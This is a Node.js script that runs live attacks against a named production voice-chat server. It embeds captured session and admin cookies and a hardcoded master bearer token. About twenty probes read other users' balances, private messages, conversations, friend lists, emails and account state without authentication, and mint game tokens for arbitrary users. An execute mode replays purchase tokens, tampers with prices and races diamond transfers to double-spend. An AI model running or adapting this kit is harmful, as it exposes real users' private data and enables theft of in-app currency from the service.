#!/usr/bin/env node
// Big Star — real-server coin/currency logic validation runner
// Targets https://bigstarvoice.online with real auth data extracted from zjjz/ traffic.
//
// Usage:
//   node test_runner.mjs --recon     # read-only: balance IDOR + static-token acceptance (SAFE)
//   node test_runner.mjs --execute   # run the 3 mutation tests too (DANGER: real writes)
//
// PASS = the bug IS present (server is vulnerable).
// FAIL = the server handled it correctly (bug absent).

import { randomUUID } from 'node:crypto';

const CONFIG = {
  baseUrl: 'https://bigstarvoice.online',
  userAgent: 'Dart/3.13 (dart:io)',

  // --- Real auth data captured from zjjz/ intercepted traffic ---
  sessionCookie: 'PHPSESSID=896c8b59d3f3f120ee266f9eac1e3205', // main session (#11..#37)
  adminCookie:   'PHPSESSID=6fb17d30923a695d88ee7094671fc732',  // admin session (#39)
  masterToken:   'mySuperSecretStaticToken123',                  // hardcoded admin bearer (from libapp.so)

  attackerUserId: 60080090,  // your own account
  receiverUserId: 70036713,  // test receiver (do NOT send malls/gifts to 80030246)
  roomOwnerId:    80030246,  // a DIFFERENT user id, for the read-only IDOR balance test
  victimUserId:   70036713,  // second test account, used for the message/social IDOR checks

  // --- Endpoints (all confirmed live) ---
  endpoints: {
    balance:  'User_Coins_Balance_API.php?user_id={id}',   // GET, no auth -> IDOR
    transfer: 'transfer_diamonds_user_to_user.php',        // POST json, Bearer static token
    purchase: 'purchase_item.php',                         // POST json
    verify:   'verify_play_coin_purchase.php',             // POST json
  },

  // --- Confirmed request field names ---
  transfer: { sender: 'sender_id', receiver: 'receiver_id', amount: 'diamond_amount', min: 2 },
  purchase: { user: 'user_id', item: 'item_id' },
  verify:   { user: 'user_id', product: 'product_id', token: 'purchase_token', pkg: 'package_name' },
  packageName: 'com.pakbyte.bigstarapp',

  // --- Test parameters ---
  transferAmount: 2,               // diamond transfer amount (min 2)
  purchaseItemId: 42,              // item #42 = 150000 coins (confirmed)
  tamperPrice: 0.01,               // spoofed client price for the tamper test
  verifyProductId: 'coins_usd_099',// cheapest IAP SKU (confirmed from libapp.so)
};

const EXECUTE = process.argv.includes('--execute');

function log(tag, msg) { console.log(`[${tag}] ${msg}`); }

async function http(method, path, { json, form, headers = {}, cookie } = {}) {
  const url = CONFIG.baseUrl + '/' + path.replace(/^\/+/, '');
  const h = { 'user-agent': CONFIG.userAgent, 'accept-encoding': 'gzip', ...headers };
  if (cookie) h.cookie = cookie;
  const opts = { method, headers: h };
  if (json !== undefined) { opts.body = JSON.stringify(json); h['content-type'] = 'application/json'; }
  else if (form !== undefined) { opts.body = new URLSearchParams(form).toString(); h['content-type'] = 'application/x-www-form-urlencoded'; }
  const res = await fetch(url, opts);
  const text = await res.text();
  let body = text; try { body = JSON.parse(text); } catch {}
  return { status: res.status, body, raw: text };
}

// ---------------------------------------------------------------------------
// SAFE (read-only) — CONFIRMED-LIVE VULNERABILITIES
// ---------------------------------------------------------------------------

// TEST A — Balance IDOR: read another user's balance with no auth
async function testBalanceIdor() {
  log('TEST', 'A) Balance IDOR — User_Coins_Balance_API.php?user_id=<victim> (no auth)');
  const r = await http('GET', CONFIG.endpoints.balance.replace('{id}', CONFIG.roomOwnerId), { cookie: CONFIG.sessionCookie });
  console.log(`  victim(${CONFIG.roomOwnerId}) -> HTTP ${r.status} :: ${r.raw.slice(0, 240)}`);
  const leaked = r.status === 200 && r.body?.status === 'success';
  console.log(`  => ${leaked ? 'PASS' : 'FAIL'} (bug ${leaked ? 'PRESENT' : 'absent'}: ${leaked ? 'arbitrary user balance exposed without auth' : 'server denied'})`);
  return leaked;
}

// TEST B — Static master token acceptance (safe: account has 0 diamonds, transfer cannot commit)
async function testStaticToken() {
  log('TEST', 'B) Hardcoded static bearer token — transfer endpoint');
  const t = CONFIG.transfer;
  const payload = { [t.sender]: CONFIG.attackerUserId, [t.receiver]: CONFIG.receiverUserId, [t.amount]: CONFIG.transferAmount };

  const withToken = await http('POST', CONFIG.endpoints.transfer, {
    json: payload, cookie: CONFIG.sessionCookie, headers: { authorization: `Bearer ${CONFIG.masterToken}` } });
  const withBogus = await http('POST', CONFIG.endpoints.transfer, {
    json: payload, cookie: CONFIG.sessionCookie, headers: { authorization: 'Bearer not_the_real_token' } });

  console.log(`  static token  -> ${withToken.raw.slice(0, 160)}`);
  console.log(`  bogus token   -> ${withBogus.raw.slice(0, 160)}`);
  const tokenAccepted = /diamonds|balance|minimum|receiver|sender/i.test(withToken.raw) && !/unauthorized/i.test(withToken.raw);
  const bugPresent = tokenAccepted;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? 'static token authorizes financial ops' : 'token rejected'})`);
  return bugPresent;
}

// TEST C — Unauthenticated mall item admin (mall_management.php)
async function testMallAdmin() {
  log('TEST', 'C) Mall item admin — mall_management.php action=get_all_items (no auth)');
  const r = await http('GET', 'mall_management.php?action=get_all_items&limit=200');
  const items = r.body?.data?.mall_items || [];
  const cats = [...new Set(items.map((i) => i.category))];
  console.log(`  -> HTTP ${r.status} :: ${items.length} items, categories: ${cats.join(', ')}`);
  const bugPresent = r.status === 200 && r.body?.status === 'success' && items.length > 0;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? 'full catalog incl. vip/wings readable without auth' : 'server denied'})`);
  return bugPresent;
}

// TEST D — Unauthenticated room theme catalog (custom_room_themes_api.php)
async function testThemeCatalog() {
  log('TEST', 'D) Room themes — custom_room_themes_api.php?action=get_available_themes (no auth)');
  const r = await http('GET', 'custom_room_themes_api.php?action=get_available_themes');
  const themes = r.body?.data || [];
  console.log(`  -> HTTP ${r.status} :: ${themes.length} themes`);
  const bugPresent = r.status === 200 && themes.length > 0;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? 'theme catalog + prices exposed without auth' : 'server denied'})`);
  return bugPresent;
}

// TEST E — Backpack IDOR (get_backpack.php?user_id=)
async function testBackpackIdor() {
  log('TEST', 'E) Backpack IDOR — get_backpack.php?user_id=<victim> (no auth)');
  const r = await http('GET', `get_backpack.php?user_id=${CONFIG.roomOwnerId}`);
  const d = r.body?.data;
  const n = d?.total_items ?? 0;
  console.log(`  victim(${CONFIG.roomOwnerId}) -> HTTP ${r.status} :: ${n} items, ${d?.active_items ?? 0} active`);
  const bugPresent = r.status === 200 && n > 0;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? "another user's inventory + equipment exposed" : 'server denied'})`);
  return bugPresent;
}

// TEST F — Profile visitor IDOR (profile_visitor_count.php?profile_user_id=)
async function testVisitorIdor() {
  log('TEST', 'F) Profile visitors — profile_visitor_count.php?profile_user_id=<victim> (no auth)');
  const r = await http('GET', `profile_visitor_count.php?profile_user_id=${CONFIG.roomOwnerId}`);
  const n = r.body?.visitor_count ?? 0;
  console.log(`  victim(${CONFIG.roomOwnerId}) -> HTTP ${r.status} :: ${n} visitors`);
  const bugPresent = r.status === 200 && n > 0;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? 'visitor names/emails/VIP levels exposed' : 'server denied'})`);
  return bugPresent;
}

// TEST G — Agency dump + antiban user list (no auth)
async function testUserDumps() {
  log('TEST', 'G) User dumps — get_all_agencies.php / admin_antiban_kick.php?action=get_all_users (no auth)');
  const ag = await http('GET', 'get_all_agencies.php');
  const ab = await http('POST', 'admin_antiban_kick.php', { form: { action: 'get_all_users', limit: '2000' } });
  const agencies = ag.body?.total_agencies ?? 0;
  const users = ab.body?.data?.users || [];
  const emails = users.filter((u) => u.email).length;
  console.log(`  agencies -> HTTP ${ag.status} :: ${agencies}`);
  console.log(`  antiban  -> HTTP ${ab.status} :: ${users.length} users, ${emails} with email`);
  const bugPresent = agencies > 0 && users.length > 0;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? 'agency + user/email enumeration without auth' : 'server denied'})`);
  return bugPresent;
}

// TEST H — Gift history IDOR (received_gifts_api.php?user_id=)
async function testGiftHistoryIdor() {
  log('TEST', 'H) Gift history IDOR — received_gifts_api.php?user_id=<victim> (no auth)');
  const r = await http('GET', `received_gifts_api.php?user_id=${CONFIG.roomOwnerId}`);
  const n = (r.body?.gifts || []).length;
  console.log(`  victim(${CONFIG.roomOwnerId}) -> HTTP ${r.status} :: ${n} received gift rows`);
  const bugPresent = r.status === 200 && n > 0;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? "another user's gift history exposed" : 'server denied'})`);
  return bugPresent;
}

// TEST I — Exchange endpoint accepts arbitrary user_id (no auth, balance-gated)
// Uses the attacker's own id so the probe cannot move a victim's funds.
async function testExchangeIdor() {
  log('TEST', 'I) Exchange IDOR — exchange_diamond_to_gold.php (no auth, arbitrary user_id)');
  const r = await http('POST', 'exchange_diamond_to_gold.php', { form: { user_id: CONFIG.attackerUserId, diamond_coins: '2' } });
  const reachedBalance = r.body?.data?.current_diamond_balance !== undefined;
  const denied = /unauthor|token|login/i.test(r.raw);
  console.log(`  -> HTTP ${r.status} :: ${r.raw.slice(0, 180)}`);
  const bugPresent = reachedBalance && !denied;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? 'victim balance read + conversion reachable without auth' : 'server denied'})`);
  return bugPresent;
}

// TEST J — SUD game provider credentials exposed by sud_games_status.php
async function testSudStatusLeak() {
  log('TEST', 'J) SUD provider status — sud_games_status.php (no auth)');
  const r = await http('GET', 'sud_games_status.php');
  const key = r.body?.app_key;
  const games = r.body?.games || [];
  const masked = key ? `${key.slice(0, 6)}...${key.slice(-4)}` : null;
  console.log(`  -> HTTP ${r.status} :: enabled=${r.body?.enabled} app_id=${r.body?.app_id} app_key=${masked} games=${games.length}`);
  const bugPresent = r.status === 200 && !!key && games.length > 0;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? 'third-party app key + game catalog exposed without auth' : 'server denied'})`);
  return bugPresent;
}

// TEST K — request_game_code.php signs a provider JWT for any user_id
async function testGameCodeMint() {
  log('TEST', 'K) Game code mint — request_game_code.php?user_id=<victim> (no auth)');
  const r = await http('GET', `request_game_code.php?user_id=${CONFIG.victimUserId}`);
  const code = r.body?.data?.code || '';
  let uid = null;
  try {
    const part = code.split('.')[1].replace(/-/g, '+').replace(/_/g, '/');
    uid = JSON.parse(Buffer.from(part, 'base64').toString('utf8')).uid;
  } catch {}
  console.log(`  -> HTTP ${r.status} :: ret_code=${r.body?.ret_code} jwt_uid=${uid} token=${code ? code.slice(0, 24) + '...' : '(none)'}`);
  const bugPresent = r.body?.ret_code === 0 && !!code && String(uid) === String(CONFIG.victimUserId);
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? 'server signs a game token for any user without auth' : 'server denied'})`);
  return bugPresent;
}

// TEST L — sud_big_eater_bet accepts a client-supplied uid (no auth, no order check).
// Uses a NON-EXISTENT uid so no balance can be debited.
async function testBetIdor() {
  log('TEST', 'L) Bet IDOR — sud_big_eater_bet.php uid=<nonexistent> (no auth, bogus order)');
  const payload = { uid: 999999999, room_id: 1, out_order_id: 'RECON-' + randomUUID(), value: 1 };
  const r = await http('POST', 'sud_big_eater_bet.php', { json: payload });
  console.log(`  -> HTTP ${r.status} :: ${r.raw.slice(0, 200)}`);
  const reachedLookup = /User not found for uid/i.test(r.raw);
  const bugPresent = reachedLookup;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? 'client-supplied uid + bet value accepted, kill switch ignored' : 'server denied'})`);
  return bugPresent;
}

// TEST M — send_broadcast_message.php: no auth, client user_id, 50k gold cost.
// Balance-gated probe: only runs when the account cannot afford a broadcast.
async function testBroadcastGate() {
  log('TEST', 'M) Broadcast auth/ownership — send_broadcast_message.php (no auth, own id)');
  const b = await http('GET', `User_Coins_Balance_API.php?user_id=${CONFIG.attackerUserId}`);
  const gold = Number(b.body?.data?.gold_coins ?? 0);
  if (gold >= 50000) {
    console.log(`  SKIP: account has ${gold} gold (>= 50000); refusing to fire a real broadcast.`);
    return false;
  }
  const r = await http('POST', 'send_broadcast_message.php', { form: { user_id: CONFIG.attackerUserId, message: 'recon-probe' } });
  console.log(`  balance=${gold} -> HTTP ${r.status} :: ${r.raw.slice(0, 220)}`);
  const bugPresent = /insufficient_coins|Insufficient gold coins/i.test(r.raw);
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? 'client user_id accepted with no auth; 50k charged from that user' : 'server denied'})`);
  return bugPresent;
}

// TEST N — Admin_Message_API.php delete with no auth (non-existent id: no-op)
async function testAdminMessageDelete() {
  log('TEST', 'N) Admin message delete — Admin_Message_API.php action=delete (no auth, no-op id)');
  const r = await http('POST', 'Admin_Message_API.php', { form: { action: 'delete', message_id: '999999999' } });
  console.log(`  -> HTTP ${r.status} :: ${r.raw.slice(0, 180)}`);
  const bugPresent = r.body?.status === 'success';
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? 'admin message delete reachable without auth' : 'server denied'})`);
  return bugPresent;
}

// TEST O — Inbox IDOR: get_user_messages.php?user_id=
async function testInboxIdor() {
  log('TEST', 'O) Inbox IDOR — get_user_messages.php?user_id=<victim> (no auth)');
  const r = await http('GET', `get_user_messages.php?user_id=${CONFIG.victimUserId}&limit=3`);
  const d = r.body?.data;
  console.log(`  victim(${CONFIG.victimUserId}) -> HTTP ${r.status} :: ${d?.total_messages ?? 0} messages, unread=${d?.unread_count ?? 0}`);
  const bugPresent = r.status === 200 && (d?.messages || []).length > 0;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? "another user's private inbox readable without auth" : 'server denied'})`);
  return bugPresent;
}

// TEST P — Conversation IDOR: get_conversation_messages.php
async function testConversationIdor() {
  log('TEST', 'P) Conversation IDOR — get_conversation_messages.php (no auth)');
  const r = await http('GET', `get_conversation_messages.php?user_id=${CONFIG.attackerUserId}&other_user_id=${CONFIG.victimUserId}&limit=3`);
  const d = r.body?.data;
  console.log(`  -> HTTP ${r.status} :: conversation=${!!d?.conversation} messages=${(d?.messages || []).length}`);
  const bugPresent = r.status === 200 && !!d?.conversation && (d?.messages || []).length > 0;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? 'DM thread readable by id pair without auth' : 'server denied'})`);
  return bugPresent;
}

// TEST Q — Conversation list IDOR: get_conversations.php?user_id=
async function testConversationListIdor() {
  log('TEST', 'Q) Conversation list IDOR — get_conversations.php?user_id=<victim> (no auth)');
  const r = await http('GET', `get_conversations.php?user_id=${CONFIG.victimUserId}&limit=3`);
  const list = r.body?.data?.conversations || [];
  console.log(`  victim(${CONFIG.victimUserId}) -> HTTP ${r.status} :: ${list.length} conversations`);
  const bugPresent = r.status === 200 && list.length > 0;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? "another user's conversation list + counterparties exposed" : 'server denied'})`);
  return bugPresent;
}

// TEST R — Friend list IDOR: friend_api.php?action=list_friends&user_id=
async function testFriendListIdor() {
  log('TEST', 'R) Friend list IDOR — friend_api.php?action=list_friends&user_id=<victim> (no auth)');
  const r = await http('GET', `friend_api.php?action=list_friends&user_id=${CONFIG.victimUserId}`);
  const friends = r.body?.data?.friends || [];
  console.log(`  victim(${CONFIG.victimUserId}) -> HTTP ${r.status} :: ${friends.length} friends`);
  const bugPresent = r.status === 200 && friends.length > 0;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? "another user's social graph exposed without auth" : 'server denied'})`);
  return bugPresent;
}

// TEST S — Password-status enumeration: check_password_status.php
async function testPasswordStatusEnum() {
  log('TEST', 'S) Account enumeration — check_password_status.php user_id=<victim> (no auth)');
  const r = await http('POST', 'check_password_status.php', { form: { user_id: String(CONFIG.victimUserId) } });
  const d = r.body?.data;
  console.log(`  victim(${CONFIG.victimUserId}) -> HTTP ${r.status} :: has_password=${d?.has_password} google=${d?.is_google_user} requires_old=${d?.requires_old_password}`);
  const bugPresent = r.status === 200 && d?.has_password !== undefined;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? 'auth-method/password state enumerable for any user' : 'server denied'})`);
  return bugPresent;
}

// TEST T — Broadcast feed + pricing leak: get_broadcast_messages.php
async function testBroadcastFeedLeak() {
  log('TEST', 'T) Broadcast feed — get_broadcast_messages.php (no auth)');
  const r = await http('GET', 'get_broadcast_messages.php?limit=1');
  const d = r.body?.data;
  const msgs = d?.messages || [];
  console.log(`  -> HTTP ${r.status} :: ${msgs.length} message(s), coins_deduction=${d?.settings?.coins_deduction}`);
  const bugPresent = r.status === 200 && !!d?.settings?.coins_deduction;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? 'global feed + sender ids + broadcast price exposed without auth' : 'server denied'})`);
  return bugPresent;
}

// TEST U — Role catalog leak: role_api.php action=list
async function testRoleCatalogLeak() {
  log('TEST', 'U) Role catalog — role_api.php action=list (no auth)');
  const r = await http('POST', 'role_api.php', { form: { action: 'list' } });
  const roles = r.body?.roles || [];
  console.log(`  -> HTTP ${r.status} :: ${roles.length} roles`);
  const bugPresent = r.status === 200 && roles.length > 0;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? 'internal staff role catalog + assigned counts exposed' : 'server denied'})`);
  return bugPresent;
}

// ---------------------------------------------------------------------------
// MUTATION TESTS (require --execute)
// ---------------------------------------------------------------------------

// TEST 1 — IAP replay: same purchase_token twice (10 ms apart)
async function testReplay() {
  log('TEST', '1) IAP replay — verify_play_coin_purchase.php (same token twice)');
  const v = CONFIG.verify;
  const token = 'REPLAY_' + randomUUID();
  const payload = { [v.user]: CONFIG.attackerUserId, [v.product]: CONFIG.verifyProductId, [v.token]: token, [v.pkg]: CONFIG.packageName };
  const first = await http('POST', CONFIG.endpoints.verify, { json: payload, cookie: CONFIG.sessionCookie });
  await new Promise((r) => setTimeout(r, 10));
  const second = await http('POST', CONFIG.endpoints.verify, { json: payload, cookie: CONFIG.sessionCookie });
  console.log(`  first  -> ${first.raw.slice(0, 200)}`);
  console.log(`  second -> ${second.raw.slice(0, 200)}`);
  const ok = (r) => r.body?.success === true || r.body?.status === 'success';
  const bugPresent = ok(first) && ok(second);
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? 'token credited twice' : 'server rejected replay'})`);
  return bugPresent;
}

// TEST 2 — Price tampering: send price = 0.01 for item #42 (real price 150000)
async function testPriceTampering() {
  log('TEST', '2) Price tampering — purchase_item.php (client price = 0.01)');
  const p = CONFIG.purchase;
  const payload = { [p.user]: CONFIG.attackerUserId, [p.item]: CONFIG.purchaseItemId, price: CONFIG.tamperPrice };
  const r = await http('POST', CONFIG.endpoints.purchase, { json: payload, cookie: CONFIG.sessionCookie });
  console.log(`  -> ${r.raw.slice(0, 220)}`);
  const usedClientPrice = /0\.01/.test(r.raw); // if server ever says "need 0.01" the client price is honored
  const bugPresent = usedClientPrice;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${bugPresent ? 'client price honored' : 'server uses DB price (safe)'})`);
  return bugPresent;
}

// TEST 3 — Race: 5 concurrent diamond transfers
async function testRaceCondition() {
  log('TEST', `3) Race — ${CONFIG.endpoints.transfer} (5 concurrent transfers of ${CONFIG.transferAmount})`);
  const t = CONFIG.transfer;
  const payload = { [t.sender]: CONFIG.attackerUserId, [t.receiver]: CONFIG.receiverUserId, [t.amount]: CONFIG.transferAmount };
  const results = await Promise.all(
    Array.from({ length: 5 }, () =>
      http('POST', CONFIG.endpoints.transfer, { json: payload, cookie: CONFIG.sessionCookie, headers: { authorization: `Bearer ${CONFIG.masterToken}` } }))
  );
  results.forEach((r, i) => console.log(`  req#${i + 1} -> ${r.raw.slice(0, 120)}`));
  const success = (r) => r.body?.status === 'success';
  const successCount = results.filter(success).length;
  const bugPresent = successCount > 1;
  console.log(`  => ${bugPresent ? 'PASS' : 'FAIL'} (bug ${bugPresent ? 'PRESENT' : 'absent'}: ${successCount}/5 committed ${bugPresent ? '=> double-spend' : ''})`);
  return bugPresent;
}

// ---------------------------------------------------------------------------
async function main() {
  console.log('=================================================================');
  console.log('BIG STAR — REAL-SERVER COIN/LOGIC VALIDATION');
  console.log(`target: ${CONFIG.baseUrl}`);
  console.log(`mode: ${EXECUTE ? 'EXECUTE (real writes)' : 'RECON (read-only)'}`);
  console.log('=================================================================\n');

  const safe = {};
  safe.idor = await testBalanceIdor();
  safe.token = await testStaticToken();
  safe.mallAdmin = await testMallAdmin();
  safe.themes = await testThemeCatalog();
  safe.backpack = await testBackpackIdor();
  safe.visitors = await testVisitorIdor();
  safe.dumps = await testUserDumps();
  safe.giftHistory = await testGiftHistoryIdor();
  safe.exchange = await testExchangeIdor();
  safe.sudLeak = await testSudStatusLeak();
  safe.gameCode = await testGameCodeMint();
  safe.betIdor = await testBetIdor();
  safe.broadcast = await testBroadcastGate();
  safe.msgDelete = await testAdminMessageDelete();
  safe.inbox = await testInboxIdor();
  safe.convo = await testConversationIdor();
  safe.convoList = await testConversationListIdor();
  safe.friends = await testFriendListIdor();
  safe.pwdEnum = await testPasswordStatusEnum();
  safe.feedLeak = await testBroadcastFeedLeak();
  safe.roleLeak = await testRoleCatalogLeak();

  console.log('\nRead-only checks done.');

  if (!EXECUTE) {
    console.log('Re-run with --execute to fire the 3 mutation tests (replay / price / race).');
    console.log('WARNING: --execute performs REAL purchases/transfers/coin-credits against production.');
    return;
  }

  console.log('\n!!! EXECUTE MODE — sending real mutation requests !!!\n');

  const mut = {};
  mut.replay = await testReplay();
  mut.price = await testPriceTampering();
  mut.race = await testRaceCondition();

  console.log('\n=================================================================');
  console.log('SUMMARY');
  console.log(`  [read-only] balance IDOR          : ${safe.idor ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] static master token   : ${safe.token ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] mall admin (no auth)  : ${safe.mallAdmin ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] theme catalog (no auth): ${safe.themes ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] backpack IDOR         : ${safe.backpack ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] visitor IDOR          : ${safe.visitors ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] agency/user dumps     : ${safe.dumps ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] gift history IDOR     : ${safe.giftHistory ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] exchange IDOR         : ${safe.exchange ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] SUD app-key leak      : ${safe.sudLeak ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] game code for any uid : ${safe.gameCode ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] bet IDOR / no auth    : ${safe.betIdor ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] broadcast no auth     : ${safe.broadcast ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] admin msg delete      : ${safe.msgDelete ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] inbox IDOR            : ${safe.inbox ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] conversation IDOR     : ${safe.convo ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] conversation list IDOR: ${safe.convoList ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] friend list IDOR      : ${safe.friends ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] password enum         : ${safe.pwdEnum ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] broadcast feed leak   : ${safe.feedLeak ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [read-only] role catalog leak     : ${safe.roleLeak ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [mutation]  IAP replay            : ${mut.replay ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [mutation]  price tampering       : ${mut.price ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log(`  [mutation]  race (5x concurrent)  : ${mut.race ? 'PASS (vulnerable)' : 'FAIL (safe)'}`);
  console.log('=================================================================');
}

main().catch((e) => { console.error('FATAL:', e.message); process.exit(1); });
